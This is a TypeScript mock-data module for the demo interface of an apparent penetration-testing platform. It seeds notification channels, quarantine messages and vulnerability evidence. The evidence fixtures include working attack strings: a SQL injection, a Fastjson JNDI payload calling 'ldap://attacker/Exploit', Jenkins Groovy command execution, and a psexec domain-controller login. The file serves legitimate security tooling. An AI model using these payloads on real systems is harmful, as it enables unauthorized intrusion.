import * as D from "../data";
import type {
  Activity,
  Asset,
  AssetInterceptRule,
  FindingRetest,
  FindingTrafficBinding,
  NotificationChannel,
  NotificationDelivery,
  Task,
  TaskArchive,
  TaskScopeRow,
  TrafficEvidenceRole,
} from "../../types";

// Requests mutate a runtime copy, never the exported fixtures. This keeps module
// initialization deterministic for tests/HMR while preserving state across mock calls.
export const mockInterceptHistory = structuredClone(D.interceptHistory);
export const mockInterceptPending = structuredClone(D.interceptPending);
export const mockInterceptDetails = structuredClone(D.interceptDetails);
export const mockTasks = structuredClone(D.tasks);
export const mockFindings = structuredClone(D.findings);
export const mockLLMRecords = structuredClone(D.llmRecords);
export const mockTaskTemplates = structuredClone(D.taskTemplates);
export const mockTaskCategories = structuredClone(D.taskCategories);
export const mockConversations = structuredClone(D.conversations);
export const mockRetests: FindingRetest[] = [];
export const mockRetestMessages: Record<number, Activity[]> = {};
export const mockContainment = structuredClone(D.taskContainment);
export const mockJudgmentRuns = structuredClone(D.judgmentRuns);
export const mockJudgmentRequests = new Map<string, (typeof mockJudgmentRuns)[string]>();

export const MOCK_NOTIFY_KINDS = [
  { kind: "dingtalk", default_rate_per_min: 20, secret_keys: ["webhook", "secret"] },
  { kind: "email", default_rate_per_min: 60, secret_keys: ["password"] },
  { kind: "feishu", default_rate_per_min: 100, secret_keys: ["webhook", "secret"] },
  { kind: "telegram", default_rate_per_min: 20, secret_keys: ["bot_token"] },
  { kind: "webhook", default_rate_per_min: 0, secret_keys: ["url", "headers"] },
  { kind: "wecom", default_rate_per_min: 20, secret_keys: ["webhook"] },
];

// デモ用の通知チャンネルと送信記録。隔離・冷却の通知と脆弱性の通知の見分けと、
// チャンネルごとの隔離・冷却のミュート設定（filter.mute_containment）を画面で確かめられるようにする。
export const mockNotifyChannels: NotificationChannel[] = [
  {
    id: 1,
    name: "緊急対応ルーム",
    kind: "dingtalk",
    enabled: true,
    mode: "realtime",
    config: { webhook: "__masked__:…demo1" },
    filter: { min_severity: "high", on_status_change: true, mute_containment: false },
    rate_per_min: 20,
    created_at: "2026-11-28T09:00:00Z",
    updated_at: "2026-12-01T00:00:00Z",
    secret_keys: ["webhook", "secret"],
  },
  {
    id: 2,
    name: "脆弱性記録 Webhook",
    kind: "webhook",
    enabled: true,
    mode: "digest",
    config: { url: "__masked__:…hook", method: "POST" },
    filter: { min_severity: "medium", mute_containment: true },
    rate_per_min: 0,
    created_at: "2026-11-29T09:00:00Z",
    updated_at: "2026-12-01T00:00:00Z",
    secret_keys: ["url", "headers"],
  },
];

export const mockNotifyDeliveries: NotificationDelivery[] = [
  {
    id: 104,
    finding_id: "0",
    event_kind: "task_quarantined",
    channel_id: 1,
    channel_name: "緊急対応ルーム",
    channel_kind: "dingtalk",
    state: "sent",
    attempts: 1,
    last_error: "",
    created_at: "2026-12-01T02:15:00Z",
    sent_at: "2026-12-01T02:15:01Z",
    next_attempt_at: "2026-12-01T02:15:00Z",
    title: "メールゲートウェイ境界診断",
    severity: "",
  },
  {
    id: 103,
    finding_id: "0",
    event_kind: "task_cooldown",
    channel_id: 1,
    channel_name: "緊急対応ルーム",
    channel_kind: "dingtalk",
    state: "sent",
    attempts: 1,
    last_error: "",
    created_at: "2026-12-01T02:10:00Z",
    sent_at: "2026-12-01T02:10:01Z",
    next_attempt_at: "2026-12-01T02:10:00Z",
    title: "決済 API 権限検査",
    severity: "",
  },
  {
    id: 102,
    finding_id: "101",
    event_kind: "finding_created",
    channel_id: 1,
    channel_name: "緊急対応ルーム",
    channel_kind: "dingtalk",
    state: "sent",
    attempts: 1,
    last_error: "",
    created_at: "2026-12-01T01:40:00Z",
    sent_at: "2026-12-01T01:40:02Z",
    next_attempt_at: "2026-12-01T01:40:00Z",
    title: "管理 API における認可バイパス",
    severity: "high",
  },
  {
    id: 101,
    finding_id: "102",
    event_kind: "finding_status_changed",
    channel_id: 2,
    channel_name: "脆弱性記録 Webhook",
    channel_kind: "webhook",
    state: "failed",
    attempts: 3,
    last_error: "接続先が応答しませんでした（デモデータ）",
    created_at: "2026-12-01T01:20:00Z",
    next_attempt_at: "2026-12-01T01:21:00Z",
    title: "設定エンドポイントからの情報露出",
    severity: "medium",
  },
];

// ── 関連トラフィック証跡 (finding traffic) ─────────────────────────────────────
// バックエンドはリクエスト／レスポンスのスナップショットを evidence テーブルに分けて保存し、フロントの詳細ページは FindingTrafficPanel で表示する。
// demo では一部の脆弱性にあらかじめバインディングを置き、スナップショットは mock のキャプチャ (data.traffic.exchanges) を直接参照する。
// 残りの脆弱性は空のバインディングを返す。このルートがないと、詳細ページは空オブジェクトを読んで bindings.length に触れ、ページ全体が落ちる。
export const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((exchange) => [exchange.id, exchange]));

export interface MockBindingSeed {
  traffic_id: string;
  role: TrafficEvidenceRole;
  note?: string;
}

// 脆弱性ごとにあらかじめ置くトラフィック証跡 (finding id → バインドしたキャプチャ)。脆弱性の意味に合うリクエストを選び、
// demo 詳細ページの「関連トラフィック」が実在するように見せる。
export const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [
    {
      traffic_id: "x-2",
      role: "proof",
      note: "q パラメーターのインジェクション payload により、応答に MSSQL のエラーがエコーされました。",
    },
  ],
  "f-2": [
    { traffic_id: "x-8", role: "baseline", note: "自分の注文 id=1001 を、正常時の対照として使いました。" },
    { traffic_id: "x-9", role: "proof", note: "id=1002 に変えて権限を回避し、他人の注文を読み取りました。" },
  ],
  "f-12": [
    { traffic_id: "x-15", role: "proof", note: "Fastjson の @type JNDI payload で、逆方向の接続を引き起こしました。" },
    {
      traffic_id: "x-16",
      role: "verification",
      note: "2 回目のリクエストで、コマンド実行が成立したことを確認しました。",
    },
  ],
  "f-15": [
    { traffic_id: "x-17", role: "baseline", note: "Jenkins Script Console に未認証でアクセスできます。" },
    { traffic_id: "x-18", role: "proof", note: "scriptText で Groovy コマンドを実行し、SYSTEM が返されました。" },
  ],
  "f-17": [
    {
      traffic_id: "x-19",
      role: "proof",
      note: "psexec で svc_deploy アカウントを使い、ドメインコントローラー DC01 にログインしました。",
    },
  ],
};

// demo は固定の電文本文を使い、詳細ページの Request/Response が空にならないようにする。
export const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": {
    req: "q=1' AND 1=CONVERT(int,@@version)--",
    resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}',
  },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": {
    req: "",
    resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"ソウル市江南区 ****","phone":"138****6021"}',
  },
  "x-15": {
    req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}',
    resp: '{"status":"error","message":"internal server error"}',
  },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};

// 実行時の状態: finding id → バインディング一覧 (追加・削除・並べ替え可、demo のメモリ状態)。初回アクセスでシードから初期化する。
export const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
export const mockFindingTrafficVersion: Record<string, number> = {};

export const mockIntents = structuredClone(D.intents);
export const mockCompanies = structuredClone(D.companies);
export const mockAssets = structuredClone(D.assets);
export const mockActivity = structuredClone(D.activity);
export type MockTaskArchiveSnapshot = {
  task: Task;
  numericTaskID: number;
  assetIDs: number[];
  assetSources: Array<[number, MockTaskAssetSource]>;
};
export type MockTaskArchive = TaskArchive & { snapshot: MockTaskArchiveSnapshot };
export const mockTaskArchives: MockTaskArchive[] = [];
export const mockTaskAssetIDs = new Map(D.tasks.map((task, index) => [task.id, index + 1]));
export const mockTaskScopes = new Map<string, TaskScopeRow[]>();
export type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
export const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();

export const UNASSIGNED_ASSET = "__none__";

export interface MockAssetTreeNode {
  key: string;
  parent?: string;
  kind: string;
  label: string;
  asset_id?: number;
  company_id?: number;
  self: number;
  total: number;
  critical: number;
  high: number;
  medium: number;
  low: number;
  last_found_at: string;
}


export type MockIntentControlResult = { ok: boolean; state?: string; error?: string };
export type MockWorkerMessage = {
  intentId: string;
  message: string;
  state: "open" | "running";
  activitySeq: number;
};

export const mockWorkerMessages = new Map<string, MockWorkerMessage>();

export const MOCK_QUARANTINE_REFUSALS: Record<string, string> = {
  forbidden_call:
    "タスクは隔離中です。Agent が禁止された操作を試みたため、止めています。理由を確かめてから、隔離を解除してください",
  repeated_denials:
    "タスクは隔離中です。拒否された操作が繰り返されたため、止めています。理由を確かめてから、隔離を解除してください",
  record_unreadable:
    "タスクは隔離中です。起動時に隔離の記録を読めなかったため、念のため止めています。記録を確かめてから、隔離を解除してください",
};


export const mockTaskRules: Record<string, AssetInterceptRule[]> = {};

export const NOT_HANDLED = Symbol("NOT_HANDLED");

export const mockCounters = {
  nextMockNotifyChannelId: 3,
  mockBindingSeq: 900,
  nextMockTaskArchiveID: 1,
  nextMockTaskAssetID: D.tasks.length + 1,
  mockActiveTask: D.ACTIVE_TASK,
  nextMockWorkerMessageActivitySeq:
    mockActivity.reduce((maximum, item) => Math.max(maximum, item.seq), 0) + 1,
  mockTaskRuleSeq: 0,
};
